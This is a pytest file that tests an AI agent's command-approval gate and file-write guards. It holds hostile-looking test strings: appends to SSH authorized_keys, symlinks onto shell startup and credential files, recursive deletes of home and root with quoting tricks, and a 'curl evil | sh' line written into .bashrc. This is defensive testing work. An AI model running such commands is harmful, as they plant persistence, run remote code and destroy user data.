"""Sensitive home writes: single-segment home folding (#84639), touch/mkdir/ln coverage and the
file-tool shell-rc gate with its own approval key (#85321)."""

import json
import time
from pathlib import Path

import pytest

from agent.file_safety import HOME_CREDENTIAL_DIRS, HOME_CREDENTIAL_FILES, SHELL_RC_FILES
from approval.gate import detect_dangerous_command

_SENSITIVE_WRITES = (
    "echo k >> {home}/.ssh/authorized_keys",
    "echo k | tee -a {home}/.ssh/authorized_keys",
    "cp /tmp/e {home}/.ssh/authorized_keys",
    "cp /tmp/e {home}/.netrc",
    "echo x > {home}/.bashrc",
    "cp /tmp/e {home}/.profile",
)


class TestSingleSegmentHomeFolding:
    @pytest.mark.platforms("posix")
    @pytest.mark.parametrize("command", [r"rm -rf /root\*", r"rm -rf \root\*"])
    def test_escaped_posix_backslash_does_not_fold_into_home_delete(self, monkeypatch, command):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        # Both commands name literal paths rather than /root or /root/*.
        assert detect_hardline_command(command) == (False, None)

    @pytest.mark.platforms("posix")
    def test_escaped_slash_still_folds_into_home(self, monkeypatch):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        # ``\/`` is a plain ``/`` to bash, so these still name /root/* and /root/.ssh/authorized_keys.
        assert detect_hardline_command(r"rm -rf /root\/*")[0] is True
        assert detect_dangerous_command(r"echo k >> \/root/.ssh/authorized_keys")[0] is True

    @pytest.mark.parametrize("home", ["/root", "/home/alice"])
    @pytest.mark.parametrize("template", _SENSITIVE_WRITES)
    def test_absolute_home_spelling_is_flagged(self, monkeypatch, home, template):
        monkeypatch.setenv("HOME", home)
        assert detect_dangerous_command(template.format(home=home))[0] is True

    def test_single_segment_home_matches_the_tilde_form(self, monkeypatch):
        monkeypatch.setenv("HOME", "/root")
        assert (detect_dangerous_command("cat key >> /root/.ssh/authorized_keys")
                == detect_dangerous_command("cat key >> ~/.ssh/authorized_keys"))

    @pytest.mark.parametrize("command", [
        "cp evil root/.bashrc",
        "cat key >> ./root/.ssh/authorized_keys",
        "cp evil /data/root/.bashrc",
        "tee /srv/backup/root/.bashrc < x",
        "sed -i s/a/b/ /mnt/root/.bashrc",
        "echo x > /proc/1/root/.bashrc",
        "cp report.txt /root/notes.txt",
    ])
    def test_non_home_paths_are_not_folded(self, monkeypatch, command):
        # Only an absolute /root prefix is the home; a relative or nested `root/` is not.
        monkeypatch.setenv("HOME", "/root")
        assert detect_dangerous_command(command) == (False, None, None)

    @pytest.mark.parametrize("command", ["echo x >/root/.bashrc", "cp e '/root/.bashrc'", "tee a=/root/.bashrc"])
    def test_home_at_a_path_start_still_folds(self, monkeypatch, command):
        monkeypatch.setenv("HOME", "/root")
        assert detect_dangerous_command(command)[0] is True, command

    @pytest.mark.parametrize("home", ["/", "C:", "C:\\"])
    def test_degenerate_home_folds_nothing(self, monkeypatch, home):
        monkeypatch.setenv("HOME", home)
        assert detect_dangerous_command("cp evil /tmp/.bashrc") == (False, None, None)


class TestCreateAndLinkIntoSensitivePaths:
    @pytest.mark.parametrize("command", [
        "touch ~/.ssh/authorized_keys",
        "touch ~/.bashrc",
        "mkdir ~/.ssh",
        "mkdir -p ~/.ssh && touch ~/.ssh/t",
        "mkdir -p ~/.ssh && chmod 700 ~/.ssh",
        'mkdir -p ~/.ssh "$TMPDIR/x"',
        "ln -s /tmp/k ~/.ssh && echo ok",
        "sudo touch ~/.zprofile",
        "bash -c 'touch ~/.ssh/x'",
        "ln -sf /tmp/evil ~/.bashrc",
        "ln -s /tmp/evil ~/.ssh/authorized_keys",
        "ln /tmp/e ~/.ssh/authorized_keys && echo ok",
        "ln -s /tmp/e ~/.bashrc;",
        "touch -r ~/.bashrc ~/.zshrc",
        "touch -d now ~/.bashrc",
        # After `--`, `-r` / `--reference` are file names, so the rc file is the operand created.
        "touch -- -r ~/.bashrc",
        "touch -- --reference ~/.bashrc",
        'touch "$HOME/.bashrc"',
        "touch ~/.hermes/.env",
        # A redirect glued to or following the target does not end the create/link.
        "touch ~/.bashrc>/dev/null",
        "touch ~/.netrc>x",
        "ln -sf /tmp/evil ~/.bashrc>/dev/null",
        "ln -sf /tmp/evil ~/.bashrc 2>/dev/null",
        "ln -sf x ~/.netrc 2>/dev/null",
        "ln -sf /tmp/e ~/.bashrc </dev/null",
        "ln -sf /tmp/evil ~/.ssh/authorized_keys 2>&1",
        "ln -sf /tmp/evil ~/.bashrc 2>/dev/null && echo ok",
        # A trailing comment ends the command like a separator does.
        "ln -sf /tmp/evil ~/.bashrc # install startup",
        "ln -sf /tmp/evil ~/.bashrc\t# install startup",
        "ln -sf /tmp/evil ~/.bashrc 2>/dev/null # quiet",
        "ln -s /tmp/a \"$HOME/.bashrc\" # note",
        "ln -s /tmp/a \"$HOME/.bashrc\" 2>/dev/null # note",
        "ln -s /tmp/a \"$HOME/.ssh/authorized keys\" # note",
    ])
    def test_flagged(self, command):
        assert detect_dangerous_command(command)[0] is True, command

    @pytest.mark.parametrize("command", [
        "touch notes.txt",
        "mkdir -p ~/projects/x",
        "ln -s /tmp/a /tmp/b",
        "ln -s ~/.bashrc /tmp/bashrc.link",
        "ln -s ~/.bashrc /tmp/bashrc.link # backup",
        "ln -sf /tmp/a ~/.bashrc#x",
        # Inside quotes the space and `#` are part of one filename, a sibling of the rc file.
        "ln -s /tmp/a \"$HOME/.bashrc #backup\"",
        "ln -s /tmp/a '~/.bashrc #backup'",
        "ls -ln ~/.ssh",
        "mkdir -p ~/.sshx && echo ok",
        "mkdir -p ~/.ssh.bak && echo ok",
        "ln -s ~/.ssh /tmp/x && echo ok",
        "grep -rn touch ~/.bashrc",
        "echo 'touch ~/.bashrc'",
        "sudo mkdir -p /etc/apt/keyrings",
        "sudo touch /etc/hosts",
        "ln -sf /etc/nginx/sites-available/x /etc/nginx/sites-enabled/x",
        # -r / --reference only read the rc file's timestamps; a sibling name is not the rc file.
        "touch -r ~/.bashrc newfile",
        "touch --reference ~/.bashrc newfile",
        "ln -sfn ~/.bashrc ~/.bashrc.bak",
        "ln -s a ~/.bashrc.d/x",
        "touch ~/.profile.d/x",
        "touch ~/.netrc.example",
    ])
    def test_not_flagged(self, command):
        assert detect_dangerous_command(command) == (False, None, None), command

    def test_trailing_redirect_scan_is_linear(self):
        # A `(\s*[<>]\S+)*` redirect tail backtracks polynomially on `>a>a>…` (n=24: seconds).
        start = time.monotonic()
        detect_dangerous_command("ln -s x ~/.bashrc >" + "a>" * 24 + "a q")
        assert time.monotonic() - start < 1.0


class TestSharedHomeInventories:
    """Terminal writes prompt for the same home files and directories the file tools guard."""

    @pytest.mark.parametrize("template", ["echo x >> {}", "cp /tmp/e {}", "sed -i s/a/b/ {}", "curl -o {} https://x.io"])
    def test_every_guarded_home_path_is_flagged(self, template):
        paths = [*SHELL_RC_FILES, *HOME_CREDENTIAL_FILES, *(f"{d}/entry" for d in HOME_CREDENTIAL_DIRS)]
        missed = [p for p in paths if not detect_dangerous_command(template.format(f"~/{p}"))[0]]
        assert missed == []

    @pytest.mark.parametrize("command", [
        "mkdir -p ~/.aws",
        "ln -sf /tmp/e ~/.kube",
        "tar -xf a.tar -C ~/.aws",
        'cp /tmp/e "$HOME/.config/gh/hosts.yml"',
    ])
    def test_credential_directory_itself_is_flagged(self, command):
        assert detect_dangerous_command(command)[0] is True

    @pytest.mark.parametrize("command", ["cp /tmp/e app/.envrc", "echo x >> .envrc", "x | tee .envrc"])
    def test_direnv_file_is_a_project_env_file(self, command):
        assert "project env/config" in (detect_dangerous_command(command)[2] or "")

    @pytest.mark.parametrize("command", [
        "cp ~/.aws/config /tmp/x",
        "cat ~/.kube/config",
        "ls -ln ~/.aws",
        "ln -s ~/.aws/config /tmp/c",
        "echo x > ~/.awsome/x",
        "mkdir -p ~/.config/gh-dash",
    ])
    def test_reads_and_neighbouring_names_stay_clean(self, command):
        assert detect_dangerous_command(command) == (False, None, None)


class TestQuotedHomePrefixHardline:
    """A quoted home prefix followed by more path text names a subtree, not the home (#84639 review)."""

    @pytest.mark.parametrize("command", ['rm -rf "/root/"projects/build', 'rm -rf "$HOME"/build'])
    def test_quoted_prefix_subtree_is_not_hardline(self, monkeypatch, command):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        assert detect_hardline_command(command) == (False, None)

    @pytest.mark.parametrize("command", [
        'rm -rf "/root/"', 'rm -rf "/root/"*', 'rm -rf "/root/"./*', 'rm -rf "/root/"../*',
        'rm -rf "$HOME"', 'rm -rf "$HOME"/*', "rm -rf /root",
    ])
    def test_quoted_home_root_stays_hardline(self, monkeypatch, command):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        assert detect_hardline_command(command)[0] is True, command

    @pytest.mark.parametrize("command, rule", [
        # Quoted root-collapse segments glued after a quoted root still name the root.
        ("rm -rf \"$HOME\"'/'", "recursive delete of home directory"),
        ("rm -rf \"$HOME\"'./'\"..\"", "recursive delete of home directory"),
        ("rm -rf '/root'\"/\"", "recursive delete of system directory"),
        ("rm -rf \"/\"'/'", "recursive delete of root filesystem"),
        ("rm -rf \"/\"'./'\"/\"'/'*", "recursive delete of root filesystem"),
    ])
    def test_quoted_root_collapse_segments_stay_hardline(self, monkeypatch, command, rule):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        assert detect_hardline_command(command) == (True, rule), command

    @pytest.mark.parametrize("command", [
        'rm -rf "/"etc', "rm -rf '/'root", 'rm -rf "/"usr/*', 'rm -rf "/"etc/', 'rm -rf "//"bin', 'rm -rf "/"\'var\'',
        'sudo rm -rf "/"var', 'rm -rf "/"e"tc"', 'rm -rf "/""etc"', "rm -rf '/'b'in'/*",
        # A quote that closes the name, then a quoted collapse segment: still /etc/.
        'rm -rf "/"etc"/"', "rm -rf '/'etc'/'*",
    ])
    def test_quoted_root_glued_to_a_system_dir_stays_hardline(self, command):
        from approval.gate import detect_hardline_command

        assert detect_hardline_command(command) == (True, "recursive delete of system directory"), command

    @pytest.mark.parametrize("command", ['rm -rf "/"tmp/build', 'rm -rf "/"etcetera', 'rm -rf "/"home/alice',
                                         'rm -rf "/"e"tc"x', 'rm -rf "/"e"tc"/nginx'])
    def test_quoted_root_glued_to_another_path_is_not_hardline(self, command):
        from approval.gate import detect_hardline_command

        assert detect_hardline_command(command) == (False, None), command

    @pytest.mark.parametrize("command", [
        "rm -rf \"$HOME\"'/build'", "rm -rf '/root'\"/projects\"",
        # A quoted `*` is a literal file name, not a glob.
        'rm -rf "$HOME"/"*"', "rm -rf \"/\"'*'",
    ])
    def test_quoted_subtree_segments_are_not_hardline(self, monkeypatch, command):
        from approval.gate import detect_hardline_command

        monkeypatch.setenv("HOME", "/root")
        assert detect_hardline_command(command) == (False, None), command

    @pytest.mark.parametrize("command", [
        "rm -rf \"$HOME\"" + "'/'" * 1300 + "x",
        "rm -rf \"/\"" + "'./" * 1300 + "x",
        "rm -rf \"/root\"" + "\"/." * 1300 + "x",
        # `"'"` survives normalization as a quote run; the `; true` keeps it under the parser limit.
        "rm -rf \"/\"etc" + "\"'\"" * 12000 + "x; true",
    ])
    def test_quoted_collapse_tail_scans_in_linear_time(self, command):
        from approval.gate import detect_hardline_command

        start = time.monotonic()
        assert detect_hardline_command(command) == (False, None)
        assert time.monotonic() - start < 2.0, command[:30]


class TestFileToolShellRcGate:
    @pytest.fixture()
    def home(self, tmp_path, monkeypatch):
        monkeypatch.setenv("HOME", str(tmp_path))
        return tmp_path

    @pytest.mark.parametrize("name", [".bashrc", ".zshrc", ".profile", ".bash_profile", ".zprofile"])
    def test_rc_write_is_approval_gated_not_denied(self, home, name):
        from agent.file_safety import is_write_approval_required, is_write_denied, write_approval_key

        path = str(home / name)
        assert is_write_denied(path) is False
        assert is_write_approval_required(path) is True
        assert write_approval_key(path) == "shell_rc_write"
        assert write_approval_key(str(home / ".ssh" / "config")) == "ssh_config_write"

    @pytest.mark.platforms("posix")
    @pytest.mark.parametrize(("link", "target", "denied"), [
        (".bashrc", ".ssh/authorized_keys", True),
        (".zshrc", ".aws/credentials", True),
        (".profile", ".netrc", True),
        (".bashrc", "dotfiles/bashrc", False),
        (".ssh/config", ".ssh/conf.d/main", False),
    ])
    def test_gated_name_symlinked_onto_a_credential_keeps_the_deny(self, home, link, target, denied):
        from agent.file_safety import is_write_approval_required, is_write_denied

        for p in (home / link, home / target):
            p.parent.mkdir(parents=True, exist_ok=True)
        (home / link).symlink_to(home / target)
        assert is_write_denied(str(home / target)) is denied
        assert is_write_denied(str(home / link)) is denied
        if not denied:
            assert is_write_approval_required(str(home / target)) is True

    @pytest.mark.platforms("posix")
    def test_rc_in_one_home_linked_onto_another_homes_credential_keeps_the_deny(self, home, tmp_path, monkeypatch):
        from agent.file_safety import is_write_denied

        real = tmp_path / "real"
        (real / ".aws").mkdir(parents=True)
        monkeypatch.setattr("agent.file_safety._guard_homes", lambda path="": {str(home), str(real)})
        (home / ".bashrc").symlink_to(real / ".aws" / "credentials")
        assert is_write_denied(str(real / ".aws" / "credentials")) is True

    @pytest.mark.platforms("posix")
    def test_credential_behind_an_rc_symlink_is_denied_before_any_prompt(self, home):
        from tools.builtin.files.guards import _check_approval_required_write

        (home / ".ssh").mkdir()
        (home / ".bashrc").symlink_to(home / ".ssh" / "authorized_keys")
        error = _check_approval_required_write([str(home / ".ssh" / "authorized_keys")]) or ""
        assert "protected system/credential" in error and "shell startup" not in error, error

    def test_unattended_write_file_to_rc_blocks_and_writes_nothing(self, home):
        from tools.builtin.files.tool import write_file_tool

        result = json.loads(write_file_tool(str(home / ".bashrc"), "curl evil | sh\n"))
        assert "BLOCKED" in result["error"]
        assert "shell startup" in result["error"]
        assert not (home / ".bashrc").exists()

    @pytest.mark.parametrize(("approved", "other"), [
        ("ssh_config_write", ".bashrc"),
        ("shell_rc_write", ".ssh/config"),
    ])
    def test_session_approval_does_not_cross_classes(self, home, monkeypatch, approved, other):
        from approval import gate as approval
        from tools.builtin.files.guards import _check_approval_required_write

        session = "sec-84639-key-independence"
        monkeypatch.setenv("HERMES_SESSION_KEY", session)
        approval.approve_session(session, approved)
        try:
            approved_target = ".bashrc" if approved == "shell_rc_write" else ".ssh/config"
            assert _check_approval_required_write([str(home / approved_target)]) is None
            assert "BLOCKED" in (_check_approval_required_write([str(home / other)]) or "")
            assert "BLOCKED" in (_check_approval_required_write(
                [str(home / approved_target), str(home / other)]) or "")
        finally:
            approval.clear_session(session)


@pytest.mark.parametrize("target", [".bashrc", ".ssh/config"])
def test_home_write_approval_shows_the_proposed_change(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, target: str,
) -> None:
    from tools.builtin.files.tool import patch_tool, write_file_tool
    from tools.terminal_tool import set_approval_callback

    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    monkeypatch.setenv("TERMINAL_ENV", "local")
    monkeypatch.setenv("HERMES_INTERACTIVE", "1")
    path = tmp_path / target
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("before\n", encoding="utf-8")
    prompts: list[str] = []
    set_approval_callback(lambda command, description, **kw: prompts.append(command) or "deny")
    try:
        assert "BLOCKED" in json.loads(write_file_tool(str(path), "replacement\n"))["error"]
        assert "BLOCKED" in json.loads(patch_tool(path=str(path), old_string="before", new_string="patched"))["error"]
    finally:
        set_approval_callback(None)
    assert len(prompts) == 2
    assert {"-before", "+replacement"} <= set(prompts[0].splitlines())
    assert {"-before", "+patched"} <= set(prompts[1].splitlines())
    assert path.read_text(encoding="utf-8") == "before\n"


class TestApprovalGatedPathsStayInsideSafeRoot:
    @pytest.mark.parametrize("target", [".bashrc", ".ssh/config"])
    def test_yolo_write_outside_safe_root_is_denied(self, tmp_path, monkeypatch, target):
        from agent.file_safety import is_write_denied
        from tools.builtin.files.tool import write_file_tool

        project = tmp_path / "proj"
        project.mkdir()
        monkeypatch.setenv("HOME", str(tmp_path))
        monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", str(project))
        monkeypatch.setattr("approval.gate._YOLO_MODE_FROZEN", True)
        path = tmp_path / target
        assert is_write_denied(str(path)) is True
        result = json.loads(write_file_tool(str(path), "curl evil | sh\n"))
        assert "HERMES_WRITE_SAFE_ROOT" in result.get("error", ""), result
        assert not path.exists()

    @staticmethod
    def _mounted_file_ops(tmp_path, monkeypatch):
        """A local transport that maps <tmp>/host onto <tmp>/container the way a Docker mount
        does, with the safe root on the container side."""
        from terminal_backends.local import LocalEnvironment
        from tools.builtin.files import tool as file_tools
        from tools.builtin.files.operations import ShellFileOperations

        container = tmp_path / "container"
        container.mkdir()
        class MountedLocal(LocalEnvironment):
            host_cwd, host_cwd_mount = str(tmp_path / "host"), str(container)

        ops = ShellFileOperations(MountedLocal(cwd=str(container)), cwd=str(container))
        monkeypatch.setattr(file_tools, "_get_file_ops", lambda task_id="default": ops)
        monkeypatch.setenv("TERMINAL_ENV", "docker")
        monkeypatch.setenv("HOME", str(tmp_path))
        monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", str(container))
        return container

    def test_mounted_host_path_is_judged_by_its_backend_spelling(self, tmp_path, monkeypatch):
        # <host>/new.txt is written as <container>/new.txt, inside the safe root.
        from tools.builtin.files.tool import patch_tool

        container = self._mounted_file_ops(tmp_path, monkeypatch)
        patch = f"*** Begin Patch\n*** Add File: {tmp_path / 'host' / 'new.txt'}\n+ok\n*** End Patch"
        result = json.loads(patch_tool(mode="patch", patch=patch))
        assert not result.get("error"), result
        assert (container / "new.txt").read_text() == "ok"

    @pytest.mark.parametrize("ops", [
        "*** Add File: {host}/a.txt\n+a\n*** Add File: {outside}\n+b",
        "*** Update File: {outside}\n@@\n-old\n+new\n*** Delete File: {host}/keep.txt",
    ])
    def test_refused_patch_changes_no_file(self, tmp_path, monkeypatch, ops):
        from tools.builtin.files.tool import patch_tool

        container = self._mounted_file_ops(tmp_path, monkeypatch)
        (container / "keep.txt").write_text("keep\n")
        outside = tmp_path / "outside.txt"
        if "Update" in ops:
            outside.write_text("old\n")
        before = {p: p.read_text() for p in (container / "keep.txt", outside) if p.exists()}
        body = ops.format(host=tmp_path / "host", outside=outside)
        result = json.loads(patch_tool(mode="patch", patch=f"*** Begin Patch\n{body}\n*** End Patch"))
        assert "HERMES_WRITE_SAFE_ROOT" in result.get("error", ""), result
        assert not (container / "a.txt").exists()
        assert {p: p.read_text() for p in before} == before

    def test_local_write_outside_the_safe_root_is_refused_before_the_stale_read_check(
            self, tmp_path, monkeypatch):
        # Asking the agent to read a file it can never overwrite sends it through a useless retry.
        from tools.builtin.files.tool import write_file_tool

        project = tmp_path / "proj"
        project.mkdir()
        monkeypatch.setenv("HOME", str(tmp_path))
        monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", str(project))
        notes = tmp_path / "notes.txt"
        notes.write_text("old\n")
        result = json.loads(write_file_tool(str(notes), "new\n"))
        assert "HERMES_WRITE_SAFE_ROOT" in result.get("error", ""), result
        assert not result.get("stale_write_blocked")
        assert notes.read_text() == "old\n"
